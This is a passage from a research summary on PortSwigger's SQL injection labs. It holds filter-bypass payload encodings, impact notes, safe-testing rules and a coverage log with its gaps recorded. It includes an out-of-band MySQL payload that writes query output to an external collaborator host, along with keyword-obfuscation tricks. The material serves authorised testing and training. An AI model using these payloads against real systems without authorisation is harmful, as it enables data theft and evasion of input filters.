- MySQL (Windows only): `SELECT YOUR-QUERY-HERE INTO OUTFILE '\\\\BURP-COLLABORATOR-SUBDOMAIN\a'`

### Filter-bypass / encoding variants

- Case: `SeLeCT`
- Inline comments: `SELECT/**/username/**/FROM/**/users`
- MySQL versioned comment: `/*!SELECT*/`
- URL-encoded keyword: `%53%45%4C%45%43%54` for `SELECT`
- XML entity: `&#x53;ELECT`, `&#83;ELECT`, full-payload `dec_entities`/`hex_entities`
- CHAR construction: `CHAR(83)+CHAR(69)+CHAR(76)+CHAR(69)+CHAR(67)+CHAR(84)`
- Hex form: `0x53454c454354` for `SELECT` (context-dependent)

## Impact notes

A confirmed finding proves the application lets input reshape database queries. Depending on the channel, that can mean: reading data the user should not see (other users' rows, hidden/unreleased content, credentials, card details, personal information); bypassing authentication and reaching privileged accounts; modifying or deleting data with persistent effects on content and behavior; and in some configurations escalating to the underlying server or other backend infrastructure, establishing a persistent backdoor, or causing denial of service. UNION and error-based channels prove read access directly; blind channels prove it by inference and are equally valid once the oracle is reproducible. OOB interaction alone proves SQL execution plus network egress from the database tier. State in the report exactly what was read or changed — never more than the evidence shows.

## Safe-testing notes

- Read-only proofs on live targets: use `SELECT`-only payloads. Never send `DROP`, `UPDATE`, `DELETE`, or any write payload against a live target, and never use stacked queries to write.
- Avoid bare `OR 1=1` on live targets: the same input can flow into `UPDATE`/`DELETE` statements elsewhere and alter or destroy data. Prefer narrow `AND` conditions and comment-only probes.
- Minimize extraction: one row, one field, or a count is enough to prove access. Do not dump tables, credentials, or personal data beyond the minimum proof value.
- OOB only via your own collaborator: never point DNS/HTTP exfiltration at third-party infrastructure, and exfiltrate only a short proof value.
- Rate limits: keep request volume low. Blind enumeration is request-heavy — bisect where possible, use modest delays, run timing attacks single-threaded, and stop as soon as the finding is proven. Re-baseline timing if the application is slow or shared.
- Second-order caution: stored payloads execute later, possibly in other users' sessions. Use inert markers and clean up test data you created.
- If a probe behaves unexpectedly (widespread errors, slowness, data changes), stop, preserve the request/response evidence, and report — do not keep firing variants.

## Coverage

- Labs enumerated: 18 (2 Apprentice, 16 Practitioner), matching the briefed list exactly. No additional SQL injection lab published after the briefed list was found in any source consulted (latest third-party track summaries, Nov 2026, still describe Labs 1–18 as the full track); none removed or renamed.
- Pages fetched in full: topic page, UNION attacks, blind SQL injection, cheat sheet, obfuscating-attacks-using-encodings. Lab solution steps for conditional errors, visible error-based, and XML filter bypass were read from official PortSwigger lab-page excerpts returned by search.
- Gaps (recorded, not invented): (1) Direct fetch of the "Examining the database" page failed with an upstream 429 and was not retried; its version/listing content is covered by the cheat sheet tables and the official page excerpt returned by search. (2) Direct fetch of the "Extracting sensitive data via verbose SQL error messages" sub-page also failed with an upstream 429 and was not retried; its technique is covered by the blind page's error-based section, the cheat sheet's error-leak rows, and the official visible-error lab excerpt. (3) The "All labs" listing page renders its lab list via script and returned headings only, so the lab count was verified against multiple independent 2026 track summaries and the official lab pages above rather than the listing itself.
- Level note: the XML filter-bypass lab is recorded as Practitioner per the brief and multiple 2026 writeups; one third-party mapping lists it as Expert. The level could not be verified from the lab page text itself (it was read via excerpt). Treat the level as provisional if it matters for planning.
